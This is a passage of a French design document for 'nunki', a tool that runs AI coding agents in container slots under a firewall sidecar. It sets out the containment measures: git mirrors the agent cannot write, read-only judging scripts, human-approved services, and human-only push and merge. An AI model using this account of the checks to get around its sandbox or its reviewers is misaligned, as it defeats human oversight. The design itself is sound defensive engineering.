l'état d'une mission non archivée ne se lit pas, ou quand le magasin d'état
ne s'ouvre pas, puisqu'il ne peut alors pas dire si cette mission tourne
dans le slot. **Une liste de missions qui ne se lit pas n'est pas une liste
vide** : le reset refuse aussi quand `missions/` ne se lit pas, en nommant le
répertoire ; et un run que le magasin d'état enregistre dans le slot bloque
le reset, que le dossier de sa mission soit listé ou non — chaque fichier
d'état non archivé est lu. Il nomme le fichier et la raison, et ne change
rien : ni
l'arbre, ni un conteneur, ni un volume. Une mission cadrée et jamais démarrée
n'a pas d'état, et se lit toujours comme rien en vol. Seules les missions non
archivées comptent, pour qu'un vieux fichier cassé ne bloque pas tous les
resets pour toujours ; le message dit comment passer : réparer le fichier,
ou, pour une mission terminée, écarter son fichier d'état — elle se lit
alors comme jamais démarrée, et `nunki mission archive` la clôt. La limite,
écrite : l'état illisible d'une mission non archivée bloque le reset de
**tous** les slots du projet, parce que le slot où elle tournait est dans le
fichier qui ne se lit pas. **Le moteur refuse de
supprimer un volume qu'un conteneur monte**, et un reset qui avalait ce refus
comme « aucun volume de ce nom » laissait les caches en place. Le reset
descend donc d'abord les conteneurs du slot — les conteneurs seulement,
jamais un volume —, puis supprime ses volumes nommés : ceux que le moteur
liste pour le projet Compose du slot (par les étiquettes que Compose pose
sur ce qu'il crée) et dont le nom déclaré est celui du slot — nom fixe, ou
préfixe par mission —, retirés par le nom que le moteur leur donne, en
distinguant « aucun volume de ce nom » d'un refus. Ceux d'une mission dont
le dossier et l'état ont disparu en sont ; les volumes des services du
projet n'en sont jamais. Un volume qu'il n'a pas pu supprimer est nommé, et
le verbe sort en erreur.

**Pourquoi un seul verbe.** Cette phase est une seule machine à états —
codeur, puis intégrateur, puis sécurité, avec des retours en arrière — et si
elle était découpée en verbes, ce serait à la session HQ de se souvenir où on
en est, de relancer le bon rôle après un rouge, de vérifier que les verdicts
portent le bon commit : exactement ce que le contexte d'une session perd.
`verify` la tient dans un état persisté ; la session HQ le lance, le regarde
(`status`, `logs`, `watch`) et intervient (`say`, `pause`, `stop`, `kill`),
elle n'orchestre pas. `verify` ne pousse jamais, ne merge jamais, n'accepte
aucun risque : ces trois gestes sont à l'humain.

**L'état de `nunki` est persisté, et verrouillé.** `nunki verify` dure des heures et doit survivre à la mort de la
session HQ, à une machine en veille, à un terminal fermé. Son état —
mission, étape, run en cours, volets joués, tentatives par lot, verdicts et
leurs `HEAD` — vit dans `~/.nunki/<projet>/hq/state/`, un fichier par mission,
écrit à chaque transition. Précisément :

- **Le verrou ne couvre que les verbes qui changent l'état** : `start`,
  `verify`, `reset`, `rebuild`, `rm`, `push`. Les verbes lecteurs — `status`,
  `logs`, `watch`, `check` — passent toujours, et `say`, `pause`, `resume`,
  `stop`, `kill` aussi : ce sont des gestes sur un run en cours, pas des
  transitions concurrentes. `nunki exec` lancé par `verify` s'exécute **sous**
  son verrou, il ne le demande pas une seconde fois.
- **L'état d'un run est persistable** : identifiant du conteneur, identifiant
  de session du harnais, pid, écrits à chaque lancement. Un run est lancé
  **détaché** et survit à la mort de la session HQ qui l'a lancé.
- **La reprise re-dérive avant de décider.** Un `nunki` qui redémarre ne croit
  pas l'état sur parole : il demande au moteur si le conteneur existe et
  tourne. Vivant : il reprend la surveillance là où elle était. Mort (une
  veille de la machine, Docker Desktop qui redémarre sans ses conteneurs) :
  le run est classé interrompu pour cause du harnais, sans consommer de
  tentative, et relancé en reprenant la session du harnais depuis le dernier
  état de reprise du journal — la reprise à froid des missions, appliquée à
  `nunki` lui-même.
- **Un verrou orphelin se lève tout seul** : il porte le pid et l'heure de
  qui l'a pris ; si ce processus n'existe plus, le verrou est libre, avec une
  ligne dans le journal de `nunki`.

**Slots et branches.** Avec un slot par rôle, les commits du codeur
n'atteindraient l'intégrateur qu'après un aller-retour par le dépôt principal,
un volet du codeur devrait repartir avec les commits de l'intégrateur, et la
mutation tournerait dans un slot sur un `HEAD` qui ne serait plus le sien.
Donc : **un slot par mission, et les trois rôles s'y succèdent** sur le même
clone et la même branche, chacun dans son profil de conteneur — `nunki` arrête
le conteneur du profil précédent et lève le suivant sur le même arbre. Les
commits ne bougent jamais entre slots ; ils ne sortent du slot que par
`nunki mission fetch`, vers le dépôt principal, au moment du push. « Un slot =
un clone, un conteneur » devient « un slot = un clone, des volumes, un
conteneur d'agent à la fois ».

**L'arbre du slot est passé à son commit.** Ce qu'un run laisse dans l'arbre
hors du commit qu'il remet — fichiers non suivis, ignorés, qui s'ignorent
eux-mêmes, sorties de build, et tout ce que le répertoire git de l'arbre
contient et qu'un git exécute ou lit — n'atteint aucun run d'un autre rôle
ni d'une autre mission. Au démarrage d'une mission et à chaque changement de
rôle, une fois le conteneur du rôle précédent retiré et avant que rien ne
lise l'arbre, `nunki` **reconstruit le répertoire git du slot depuis le
miroir**, que nul run n'écrit : `HEAD` sur la branche de la mission ; une
configuration écrite par `nunki` (format d'objets du miroir,
`core.filemode`, `core.ignorecase` et `core.precomposeunicode` lus dans la
configuration du miroir, `origin` tel que `nunki` le nomme) ; un pack, tiré
du miroir, des objets atteignables depuis le commit remis et depuis la
pointe de la base ; `refs/heads/<branche>` au commit remis ;
`refs/remotes/origin/<base>` à ce que `fetch_origin` a ramené en dernier,
jamais à ce que dit le slot ; l'index. Rien d'autre n'est gardé — ni notes,
étiquettes, autres branches, refs de remplacement, opération en cours,
`modules/`, `worktrees/`, `shallow`, hooks, ni configuration du slot. Puis
il ramène l'arbre exactement à ce commit (`read-tree --reset -u`, `clean
-xdff`, depuis le miroir). Entre deux runs d'un même rôle du même cadrage,
rien n'est touché : un run relancé garde son travail non commité et une
opération en cours. Le HQ note à qui l'arbre a été passé
(`hq/handed/<slot>`). Le prix : un `target/` froid et un pack de
l'historique à chaque passage ; le slot ne garde qu'une branche.

**Un slot est un clone et un miroir.** L'arbre du slot est monté dans le
conteneur de l'agent, son `.git` compris : l'agent y commite, et il y écrit
aussi, s'il le veut, une configuration, des hooks ou des refs. C'est pourquoi
l'hôte ne lance jamais git dans un slot. Chaque slot a un **miroir**
(`<projet>-slots/.nunki-git/<slot>`), jamais monté, que seul l'hôte écrit :
tout git que `nunki` lance à propos d'un slot — portes, `slot reset`,
`mission fetch`, l'aiguillage du lancement — lit ce miroir. Ce que `nunki`
réécrit dans le slot (la branche, son extraction, `origin/*`, l'index), il
l'écrit en fichiers. `slot rm` emporte le miroir.
- *Pas de sous-modules dans un slot.* Un commit ou un index qui porte un
  gitlink est refusé par toute opération qui prendrait l'arbre du slot pour
  arbre de travail (porte 1, `slot reset`, l'aiguillage), avec un message qui
  nomme le chemin et dit que rien n'a été lancé. Ces opérations forment une
  liste fermée (`ls-files`, `read-tree`, `update-index`, `clean`) et tournent
  sans descente dans les sous-modules.
- *Ce qui sort du slot est ce qui a été jugé.* De son slot, `nunki` ne prend
  que la branche de la mission (`refs/heads/<branche>`, `--no-tags`) : le
  miroir ne tient aucune étiquette du slot. `mission fetch` et `nunki push`
  ne rapportent et ne publient que le commit que les portes et les verdicts
  ont jugé, par son id ; ils refusent quand la branche du slot n'est pas ce
  commit, et `push` vérifie de nouveau la pointe côté projet avant de
  pousser.
- *La base est celle de l'hôte.* Le lancement rafraîchit `origin/<base>`
  depuis le chemin du projet tel que `nunki` le connaît, jamais depuis le
  `remote.origin.url` du slot, et l'hôte l'enregistre
  (`refs/nunki/origin/<base>`). Les portes ne lisent la base que là.
- *Une mission part d'une base fraîche.* Quand `mission start` crée la
  branche de mission, la branche de base du slot lui-même est amenée à celle
  du projet, qui vient d'être lue — en avance rapide seulement : une base de
  slot qui porte un commit que le projet n'a pas reste où elle est, et
  `mission start` le dit. La branche sur laquelle le slot se trouve n'est
  jamais déplacée sous son arbre.
- `nunki check` porte une ligne, *l'hôte ne lance aucun git dans un slot*,
  verte quand chaque slot se lit par son miroir, ambre quand un slot est
  illisible depuis l'hôte, porte un gitlink, ou quand son `.git/config`
  porte une clé que git exécuterait : elle nomme alors chaque clé et dit que
  rien n'a été lancé. Ambre et non rouge, parce qu'aucune restriction n'est
  rompue ; jamais vert, parce qu'un agent l'a posée.

**Une mission part d'une base que le slot a rafraîchie.** Un slot est un
clone, et un clone écrit son propre `dev` une fois : rien ne le rebouge
ensuite. Sans rafraîchissement, chaque mission après la première partirait de
la base telle qu'elle était le jour où le slot a été créé, et sa pull request
s'ouvrirait contre une base qui a avancé. L'`origin` d'un slot étant le dépôt de la machine et non la forge, le
rafraîchir est une opération locale qui ne demande pas de réseau ; elle est
faite au moment où le slot passe sur la branche de la mission, jamais en cours
de mission, et son échec est dit plutôt qu'avalé — partir d'une base qu'on n'a
pas pu rafraîchir est exactement le silence que cela remplace.

**Et une branche qui porte déjà du travail est reprise, jamais repositionnée.**
`checkout -B` repointe une branche sur son point de départ : `checkout -B
mission/x dev` sur une branche portant un commit de travail la laisse n'en
porter aucun. Tout lancement qui trouverait le slot sur une autre branche — un
humain qui regarde quelque chose, un changement de rôle qui n'est pas revenu —
paierait le travail de la mission pour y retourner.

**Les services et le lancement de l'application.** Il faut que quelqu'un
relance le livrable pour la sécurité une fois le conteneur de l'intégrateur
arrêté. Trois règles, et une seule mécanique quelle que soit la forme de la mission :

1. **Les services sont levés une fois par slot**, sous un nom de projet
   Compose stable, et **jamais arrêtés entre deux profils**. Seuls le sont
   ceux que la mission déclare, et ce dont ils dépendent, **dans le rendu
   qu'un humain a approuvé** : le fichier de services est à l'humain, et il
   est lu au commit d'où part la branche de la mission — là où son `HEAD`
   rejoint la base que l'hôte a enregistrée — par le miroir, jamais dans
   l'arbre ni dans les commits de la branche. Aucun agent ne l'amende, pas
   même un intégrateur dont le câblage le nomme : la porte 4 refuse tout
   commit qui le touche, et une modification que les services demandent est
   proposée dans `PR.md`, pour que l'humain la fasse. Tant qu'un commit
   refusé est encore sur la branche, le profil système lève ce que l'humain a
   approuvé, et la mission ne s'arrête pas sur un rendu que personne ne
   lèvera. Il est relu dans un modèle fermé (par service : `image`,
   `environment` en
   littéraux explicites, `command`, `entrypoint`, `healthcheck`,
   `depends_on`, `working_dir`, des volumes nommés ; au niveau supérieur,
   `services` et des noms de volumes, sans valeur) ; toute autre clé, un
   `networks` de premier niveau, une ancre, un alias, une balise, une clé de
   fusion, une directive, un second document ou une clé en double refusent
   le fichier entier, en le nommant. **Ce que le fichier porte, c'est
   l'analyseur YAML qui le dit, jamais une seconde lecture du texte** : une
   ancre, un alias ou une balise sont pris dans ses propres événements, sur
   n'importe quel nœud, et refusent avec leur ligne — une lecture du texte
   écrite à la main a été mesurée aveugle derrière un retour chariot seul,
   ou derrière une apostrophe au milieu d'une valeur. Ce que les événements
   ne disent pas — une directive, un second document, `...` — se lit à la
   première colonne de chaque ligne, sans rien suivre d'une ligne à l'autre.
   Et une ligne finit par LF ou CRLF : un NEL, un LS ou un PS brut, et un CR
   que ne suit pas un LF, refusent le fichier où qu'ils soient. `nunki` émet
   son propre rendu canonique, chaque `$` doublé pour que Compose
   n'interpole rien ; c'est ce rendu qui est montré
   (`nunki services --show`), haché, approuvé (`nunki services --approve
   <empreinte>`, refusé si le rendu a changé depuis qu'il a été montré) et
   levé. Un rendu que personne n'a approuvé ne lève aucun service et rend la
   mission à l'humain. Une mission dont l'intégrateur ou l'agent de sécurité
   lèvera ce profil pose la question à son lancement, quand l'humain est là :
   `nunki mission start` lit le fichier sur la branche de la mission, au
   commit d'où elle part, et ne démarre rien sur un rendu que personne n'a
   approuvé, qu'il montre. Les `ports` sont retirés du rendu : l'agent joint un
   service par son nom, et un port publié entrerait en collision d'un slot
   à l'autre. Avant de lever un profil, les conteneurs du projet dont la
   définition n'est pas celle qui est approuvée sont arrêtés, jamais leurs
   volumes ; l'étiquette de conteneur `nunki.services` est à `nunki`. L'état que
   l'intégrateur a posé — migrations jouées, fixtures — survit ; seul le
   conteneur d'agent change. Un service que le profil lève, qui avait un
   conteneur avant le lancement et qui, après un `up` en échec, en est sorti
   sur un code autre que 0, est dit en une ligne : son conteneur, ce code,
   et la commande du moteur qui retire ce conteneur sans aucun de ses
   volumes. `nunki` ne la lance jamais lui-même : ce que le conteneur
   gardait dans son propre système de fichiers et dans les volumes anonymes
   de son image ne reviendrait pas.
2. **Lancer l'application n'est le travail d'aucun agent : c'est `nunki` qui la
   démarre**, par `nunki exec`, dans le profil de l'agent qui va la tester ou
   l'attaquer, avant de lancer cet agent. Il le fait à partir d'un **script
   de lancement qui appartient au projet** : le fragment de stack en fournit
   un par défaut (`run.sh` : comment on démarre une application de cette
   stack), `nunki.yaml` peut le remplacer, l'en-tête de mission peut le
   préciser, et quand l'intégrateur est appelé, ce script fait partie de son
   câblage — il peut l'amender et le commite, et c'est cette version que
   `nunki` utilise ensuite. Un projet sans exécutable (une bibliothèque) déclare
   `run: none`, et l'agent sécurité travaille sur le code et l'artefact de
   build.

   | forme | qui démarre l'application, à partir de quoi |
   |---|---|
   | intégration puis sécurité | `nunki` la démarre pour l'intégrateur, puis la redémarre pour la sécurité, avec le script tel que l'intégrateur l'a commité, sur les mêmes services jamais arrêtés |
   | sécurité seule, sans services | `nunki` la démarre pour la sécurité avec le script de la stack ou du projet ; `run: none` pour une bibliothèque |
   | code seul | rien à démarrer, personne n'est appelé |

   **Ce que le script de lancement ne doit pas faire.**
   `nunki` lance ce script détaché dans le conteneur de l'agent et reconnaît le
   processus **à l'identifiant posé sur sa ligne de commande** — la même
   mécanique que pour un run de harnais ou une campagne de mutation. Un
   script qui finit par `exec` remplace son propre processus, donc sa ligne
   de commande, donc l'identifiant : la vérification de vivacité répond
   « terminée » sur une application qui tourne. Le fragment de stack le dit
   en commentaire et n'`exec` pas, et le test live joue les deux formes côte
   à côte pour que la différence soit mesurée et non affirmée.

   **Le bloc `volumes:` du projet est fusionné avec ceux du slot** : sous
   Compose v5.1.2, un service qui nomme un volume que le
   document ne déclare pas rend le projet entier invalide (`service "db"
   refers to undefined volume dbdata: invalid compose project`). Et c'est
   précisément là qu'un projet range ce qui doit survivre à une bascule de
   profil, donc l'oublier reviendrait à jeter l'état que la règle 1 existe
   pour garder. Un projet ne peut pas nommer un volume en `nunki-<slot>-` :
   ceux-là sont au slot, et le lui donner serait lui tendre le cache de
   compilation ou les sessions du harnais.

   **Le projet Compose porte la session, puis le slot** : `nunki-<session>-<slot>`,
   les huit premiers caractères de l'identifiant que `sessions.json` donne au
   dépôt. Le slot seul ne suffit pas : deux projets qui ont chacun un slot
   `one` seraient **le même projet Compose** — un seul jeu de conteneurs, un
   seul réseau, un seul volume de harnais portant les sessions des deux
   projets. Lancer une mission sur l'un recréerait les conteneurs de l'autre
   sous un agent en train de travailler, et le `locks/one` de chaque HQ dirait
   que le slot est libre. La session d'abord, pour
   qu'un `docker ps` groupe les conteneurs d'un projet.

   La sécurité attaque ainsi exactement ce que l'intégrateur a validé quand
   il est passé, et sinon ce que le projet déclare comme façon normale de
   démarrer. Aucun agent ne décide comment on lance l'application, et il n'y
   a qu'un mécanisme à coder.
3. **L'arbre reste en lecture seule pour la sécurité**, et c'est le fragment
   de stack qui déclare les **répertoires que l'exécution doit pouvoir
   écrire** (`target/`, `.next/`, caches), montés comme volumes propres au
   profil et au cadrage de la mission
   (`nunki-<slot>-security.<mission>.<cadrage>.<chemin>`). Ce qui n'est pas
   déclaré reste fermé.

   **Deux conditions, et il faut les deux.** Un
   volume nommé monté sur un sous-chemin d'un bind en lecture seule :

   - **prend sa propriété de l'image** — si l'image ne porte pas ce
     répertoire, le volume naît à `root` et un conteneur sans capacité ne
     peut rien y faire ; s'il le porte et qu'il est `chown`é à l'agent, le
     volume arrive à l'agent. C'est donc la couche `nunki` de l'image qui crée
     ces répertoires, à partir de `writable.txt` ;
   - **exige que le point de montage existe aussi dans la source du bind**,
     sinon le conteneur ne démarre pas du tout (`create mountpoint for
     /work/tree/target: read-only file system`). `nunki` crée donc le
     répertoire vide dans l'arbre du slot avant de lever le profil — c'est
     un répertoire que le projet ignore, invisible à `git status`, donc la
     porte 1 reste verte.

   La profondeur ne change rien : `packages/web/node_modules` se comporte
   comme `target`. Et comme une image périmée porte le même tag, `nunki` ne peut
   pas voir la différence avant de lever : il **demande au conteneur levé**
   si ces répertoires sont réellement inscriptibles, et nomme
   `nunki slot rebuild` sinon. Sans cette question, la seule mesure qui compte
   ici ne serait garantie par rien à l'exécution.

**La forme déclarative des conteneurs : Compose, généré par `nunki`.** Compose est un plugin de la
CLI, pas une notion de l'API : « un Compose levé par l'API » n'existe pas.
Les deux issues pures étaient mauvaises — appeler `docker compose` sur un
fichier écrit à la main enferme dans une CLI, et un format propre réinvente
Compose à moitié. La voie retenue : **Compose reste le format**, connu de
tous et celui dans lequel le projet écrit ses propres services ; **`nunki`
génère le fichier** de chaque profil à chaque lancement, à partir de
`nunki.yaml`, du fragment de stack et de l'en-tête du `MISSION.md` (image,
utilisateur et uid, montages, variables, réseau, capacité donnée à
l'entrypoint, liste blanche calculée, services du projet inclus) — et n'y
touche plus jusqu'au lancement suivant, à une exception près : `nunki verify`
y ajoute une base d'avis que l'hôte a remplie après coup (porte 8, 4.4) ; puis un
**adaptateur de moteur** l'exécute — `docker compose` ou
`podman-compose`, et le chemin de la socket — et ne fait rien d'autre. `nunki`
n'invente aucun format, et la frontière de moteur subsiste, réduite à ce
qu'elle doit être. Le devcontainer et sa CLI en Node ne sont plus une
dépendance ; `devcontainer.json` survit en vue IDE du profil interactif.

Les micro-VM restent une option de second rideau, pour le seul rôle qui
attaque, le jour où `nunki` tournerait sur un Linux natif sans VM devant ses
conteneurs, ou pour un livrable dont les données le justifient. Sur macOS et
sous WSL, la VM de Docker Desktop est déjà une frontière entre les conteneurs
et la machine ; ce qui compte tout de suite est de ne jamais donner à un
conteneur d'agent ce qui rend l'évasion triviale (4.1 bis).

**Le moteur est écrit en Rust.** Un seul fichier bash de plusieurs milliers
de lignes serait illisible et impossible à tester unitairement. Ce que le
choix engage : un binaire unique `nunki`, sans runtime à installer sur la
machine de l'humain ; des types pour les états d'une mission, d'un slot et
d'un verdict, qui rendent les transitions du flux 4.5 vérifiables à la
compilation ; des tests unitaires sur le moteur et des tests d'intégration
contre de vrais `git` et un vrai Compose. Ce que le moteur
continue de déléguer au shell : les fragments par stack (batterie, mutation,
caches, domaines) et les scripts que les conteneurs exécutent, parce qu'ils
tournent dans le conteneur et non dans `nunki`.

Pourquoi un langage typé pour « lancer des commandes » : parce que `nunki` n'est pas un script qui enchaîne des
commandes, c'est un programme qui **tient un état** — quel slot porte quelle
mission, sur quel `HEAD`, avec quel verdict de quel rôle, combien de volets
joués — et qui **lit des sorties** (JSON du harnais, résultat de mutation) et
**décide en attendant** (`watch`, délais). Le flux 4.5 est une machine à
états ; les types la font respecter à la compilation, les tests la vérifient
sans conteneur, et une sortie de forme inattendue devient une erreur au lieu
d'un silence. Rust plutôt que Python achète en plus le binaire unique sans
runtime ; il coûte du temps d'écriture, et c'est accepté.

**Les slots sont construits par `nunki`, pas repris d'un outil tiers.** Des outils existent qui isolent un agent dans un
clone et un conteneur (section 5), mais aucun n'a été conçu avec la
contrainte qui fait la sécurité du slot — un `origin` inatteignable depuis le
conteneur — et deux des quatre sont morts ou mourants. Un slot, c'est un
`git clone` local, des conteneurs levés par le Compose généré, et des volumes
nommés ; la doctrine autour est ce qui compte, et elle est ici. Ce qu'on perd
en construisant : la vue d'ensemble graphique que ces outils offrent, absente
de `nunki` au départ.

**Le moteur de conteneurs est derrière une frontière**, comme le harnais,
**et cette frontière n'est pas minuscule.** Voici ce qui diffère réellement
entre `docker compose` et `podman-compose` pour tenir ce que 4.1 bis et les
profils exigent. L'adaptateur de moteur porte, et lui seul :

| ce qui diffère | Docker Compose | podman-compose |
|---|---|---|
| partage d'espace réseau pour le sidecar | l'agent rejoint le pare-feu : `network_mode: "service:<pare-feu>"` **sur le service d'agent** (voir le sens, plus bas) | seulement `container:<nom>`, nom généré à connaître avant |
| mappage des utilisateurs en mode sans root | sans objet | `userns_mode: keep-id`, propre à Podman |
| joindre l'hôte sur déclaration | `host.docker.internal` via `host-gateway` | `host.containers.internal` natif, `host-gateway` mal supporté |
| inclusion des services du projet | `include:` fonctionne | `include:` plante — donc **`nunki` émet lui-même le rendu** des services du projet, relu dans un modèle fermé et approuvé (4.2, règle 1), dans le Compose généré, sur les deux moteurs |
| conditions de démarrage entre services | `service_healthy`, `service_completed_successfully` | la première buguée, la seconde absente |
| profils Compose | fiables | bugués — donc **un fichier par profil** avec un nom de projet stable, jamais `profiles:` |
| adresse du résolveur | dépend du **mode réseau**, pas de la plateforme | idem, autres adresses (aardvark, pasta, slirp) |
| commande et socket | `docker compose`, socket détectée | `podman-compose`, socket détectée |

**Le sens du partage d'espace réseau, vérifié par exécution.** Si
`network_mode: "service:<agent>"` est écrit sur le sidecar — le pare-feu
rejoint l'agent —, sur Docker Compose v5.1.2 et dans ce sens, **l'agent démarre le premier** et le sidecar second (il en dépend),
donc l'agent a un réseau avant que la moindre règle soit posée, ce qui
contredit 4.1 bis §2. Le sens juste est l'inverse : **le pare-feu possède
l'espace réseau, l'agent le rejoint** (`network_mode: "service:<pare-feu>"`
sur le service d'agent) et l'attend par `depends_on: { <pare-feu>: {
condition: service_healthy } }`. Mesuré dans ce sens : le sidecar pose ses
règles, passe healthy, et l'agent démarre ensuite — avec `cap_drop: [ALL]`,
`no-new-privileges` et l'uid de l'hôte, que le partage d'espace réseau
n'affecte pas. **Conséquence pour le générateur** : Compose refuse
`network_mode` et `networks` sur le même service (« mutually exclusive
`network_mode` and `networks`: invalid compose project », mesuré) — donc
c'est **le pare-feu** qui s'attache au réseau des services du projet et qui
porte les ports, jamais l'agent.

**Le changement de profil ne touche pas aux services, vérifié par exécution.** Sous un nom de projet stable, lever un second fichier qui
**redéclare les services du projet à l'identique** laisse leurs conteneurs
intacts — même identifiant, même heure de démarrage (mesuré). Un fichier qui
les **omet** ne les arrête pas non plus, mais Compose les signale comme
« orphelins » à chaque commande. Donc la règle du générateur : **le profil
système redéclare à l'identique les services que la mission déclare**, et
`nunki` ne passe jamais `--remove-orphans` ; le profil mission n'en déclare
aucun. Les services restent levés d'un profil à l'autre parce que `nunki`
ne retire jamais d'orphelin et que l'arrêt avant levée garde les
définitions approuvées. Arrêter le conteneur d'agent du profil
précédent reste un geste explicite de l'adaptateur de moteur.

Une bonne part de ces différences sont des bugs ouverts de `podman-compose`,
pas des choix de conception. D'où : **la première version ne vise que
Docker** — Docker Desktop sur macOS et sous WSL, Docker Engine dans WSL. **Podman est une cible seconde**,
documentée par ce tableau pour qui l'implémentera, avec la note honnête que
tant que `podman-compose` porte ces bugs, son adaptateur devra contourner ou
générer un Compose plus simple. Rien d'autre du moteur ne remonte dans `nunki`.

**La base des images, et pourquoi elle n'est pas la même partout.**

- **Les images de stack — les conteneurs d'agent — sont sur une base
  glibc** (Debian slim). musl coûte trop cher là où le travail a lieu : les
  wheels `manylinux` de Python sont glibc et retombent sinon sur une
  compilation depuis les sources, les binaires natifs préconstruits de Node
  visent glibc, Rust change de cible, et la pile de thread par défaut de musl
  (128 Kio contre 8 Mio) fait tomber des logiciels qui ne s'y attendent pas.
- **Le sidecar pare-feu est sur Alpine**, avec son dnsmasq compilé (4.1 bis).
  Mesuré : `debian:bookworm-slim` porte des vulnérabilités critiques et
  hautes **dont aucune n'est corrigeable** — Debian les marque « ne sera pas
  corrigé » — et le sidecar fini sur Debian en accumule davantage, pour
  154 Mo ; sur Alpine, le même sidecar est à 0 critique et 0 haute, pour
  27 Mo.

L'asymétrie est assumée parce que le calcul de risque n'est pas le même : le
conteneur d'agent n'a **aucune capacité** et vit derrière le pare-feu, tandis
que le sidecar détient `NET_ADMIN` et **son socket d'écoute est joignable
depuis l'espace réseau que l'agent partage**. C'est le pire endroit du système
pour accumuler des CVE, et le seul où l'on paie une étape de build pour les
éviter. Ce que ça coûte : deux profils de vulnérabilités à suivre au lieu
d'un. **Ils sont surveillés dans le temps** : chaque lundi, et sur une pull request qui touche ce dont les
images sont faites, la CI construit les trois images comme un projet les
obtient (`nunki init`, puis `nunki slot rebuild`) et les passe à Trivy, épinglé
par version et par somme de contrôle plutôt qu'en action tierce. Elle est
rouge pour une vulnérabilité critique ou haute **qui a un correctif** ; les
autres sont listées sans bloquer, puisque personne ne peut agir sur une
CVE sans correctif.

**Les fragments de stack.** Un dossier par stack dans le home du projet,
`~/.nunki/<projet>/stacks/<nom>/`, **jamais dans le dépôt** : l'outillage de développement n'a pas à vivre dans
l'historique d'un projet, pas plus que les réglages d'un éditeur. Les
fragments appartiennent au projet orchestré, jamais à `nunki` (4.1 bis). Les
scripts qu'un conteneur exécute — `prepush.sh`, `system.sh`, `mutation.sh`,
`run.sh` — y sont **montés en lecture seule, fichier par fichier**, à
`/work/stack/` : ce qui juge l'agent est hors de sa portée par construction, et
plus seulement par une porte. Le Dockerfile, `allow.txt` et `writable.txt` ne
sont lus que sur l'hôte. Le dossier porte :
un Dockerfile (étapes d'image), `allow.txt` (domaines des dépendances),
`Dockerfile.addon` et `Dockerfile.stages` (ce que la stack ajoute sur l'image
d'une autre — « plusieurs stacks », ci-dessous), `prepush.sh` (section de
batterie), `system.sh` (les tests système de
l'intégrateur), `mutation.sh` (commande de mutation, qui reçoit dans
`NUNKI_BASE` le point de fourche de la branche — porte 7),
`run.sh` (comment on démarre une application de cette stack, par défaut),
`writable.txt` (les répertoires qu'une exécution doit pouvoir écrire quand
l'arbre est en lecture seule), `caches.txt` (les caches que la chaîne d'outils
tient **hors de l'arbre** — registre de paquets, cache de compilation — un
chemin absolu par ligne, chacun gardé comme volume nommé **par cadrage de
mission et par rôle**
(`nunki-<slot>-cache.<mission>.<cadrage>.<rôle>.<chemin>`) : un cache qu'un
rôle écrit — ou que du code de l'arbre écrit pendant son run — n'est lu ni
par un autre rôle ni par une autre mission, y compris une mission recadrée
sous le même identifiant. Le prix : des caches froids à chaque mission et à
chaque rôle ; c'est la stack qui les nomme, parce qu'un chemin comme
`/home/agent/.cargo/registry` monté par le cœur pour toute stack donnerait
à un projet Python un volume
`cargo` vide et aucun pour pip), `perimeter.yaml` (zone de
tests pour une mission de tests), `advisories.txt` (où la base d'avis de la
stack vit **sur l'hôte**, puis la commande qui la remplit ; fichier plat,
jamais monté ; la base est à l'outil et remplie par l'hôte, jamais par
`nunki` — voir la porte 8 en 4.4), `security.sh`
(audit de dépendances, scan de secrets, analyse statique — la sécurité
mécanique, porte 8, définie en 4.4), `versions.txt` (où le dépôt épingle les
versions de sa chaîne d'outils — ci-dessous). Un
fragment est un script ou un fichier plat, jamais du code de `nunki`. Les trois
premières stacks sont Rust, Python et Next.js. Les trois sont écrites, et `nunki init` refuse un nom qu'il ne connaît pas plutôt
que de laisser un répertoire vide qui se lit comme configuré.

**Les versions sont celles du dépôt, pas celles du fragment.** Le Dockerfile d'un fragment porte des valeurs par
défaut — `RUST_VERSION=stable`, `python:3.12`, `node:22`, une version de
pnpm. Un dépôt qui épingle autre chose demande à sa chaîne d'outils une
version que l'image n'a pas, et la chaîne d'outils part la chercher derrière
un pare-feu qui ne nomme aucun de ses hôtes : un `rust-toolchain.toml` qui
épingle une version exacte et la cible `wasm32-unknown-unknown` échoue sur une
image qui porte `stable`.

- **Le fragment dit où lire, le cœur sait lire.** `versions.txt` tient une
  ligne par argument de build du Dockerfile : l'argument, le fichier du dépôt,
  une clé dans un `.toml` ou un `.json` (`-` pour un fichier texte), et
  un motif facultatif dont `{}` est la version (`pnpm@{}` tire `11.15.0` de
  `pnpm@11.15.0+sha512.…`). Dans un fichier texte, la version est sur la
  première ligne qui commence comme le motif : un fichier de verrouillage
  nomme chaque paquet résolu, un par ligne, et c'est ainsi que l'image Next
  prend les navigateurs de la version de Playwright que le projet a résolue
  (`'@playwright/test@{}':` dans `pnpm-lock.yaml`), et non ceux qu'elle
  porterait par défaut — une batterie système refuse de démarrer sur un
  écart, et le CDN de Playwright n'est sur aucune liste. Sans motif, ou avec
  un motif qui commence par la version, c'est la première ligne, comme dans
  `.nvmrc`. Le cœur connaît trois formats de fichier et aucune
  stack : lire `Cargo.toml` ou `package.json` depuis le cœur, c'est la stack de
  retour dans le cœur (3.2). Plusieurs lignes pour un argument sont essayées
  dans l'ordre, et la première version **exacte** gagne ; un intervalle
  (`>=20`, `^3.12`) ou un alias (`lts/iron`) est refusé, puisque le traduire
  en étiquette d'image serait deviner. Rien d'exact pour un argument
  facultatif : la valeur par défaut du Dockerfile reste, et `nunki slot
  rebuild` le dit, argument par argument, avec la raison pour chaque source.
- **Le fragment dit ce qui doit être épinglé.** Une ligne `require: ARG
  [ARG…]` de `versions.txt` nomme les arguments que le dépôt doit épingler ;
  le deux-points ne peut pas figurer dans le nom d'un argument, donc aucune
  ligne de source n'est lue comme elle. Un argument requis qu'aucune ligne ne
  lit est une erreur qui nomme le fichier et la ligne. Les fragments livrés
  requièrent `RUST_VERSION` (Rust), `PYTHON` (Python), `NODE` et `PNPM`
  (Next.js) ; composants, cibles et Playwright restent facultatifs : une liste
  vide est une réponse, et un projet sans Playwright n'a rien à épingler.
  Quels arguments sont requis est écrit dans le fragment, jamais dans le cœur
  (3.2).
  - **Une version requise contient un chiffre avant son premier tiret.** La
    valeur est coupée à son premier `-`. Si la première partie contient un
    chiffre, c'est une version : `1.99`, `22`, `3.12`,
    `1.89.0-x86_64-unknown-linux-gnu`. Sinon, c'est un canal, et un canal
    bouge : `stable`, `beta`, `nightly`, `lts` et `latest` sont refusés comme
    un intervalle, avec la raison, et la source suivante est essayée. Un canal
    n'est accepté que suivi d'une date écrite `AAAA-MM-JJ`, seule ou suivie
    d'un `-` : c'est un canal daté (`nightly-2026-11-01`,
    `nightly-2026-11-01-x86_64-unknown-linux-gnu`). La forme de la date est
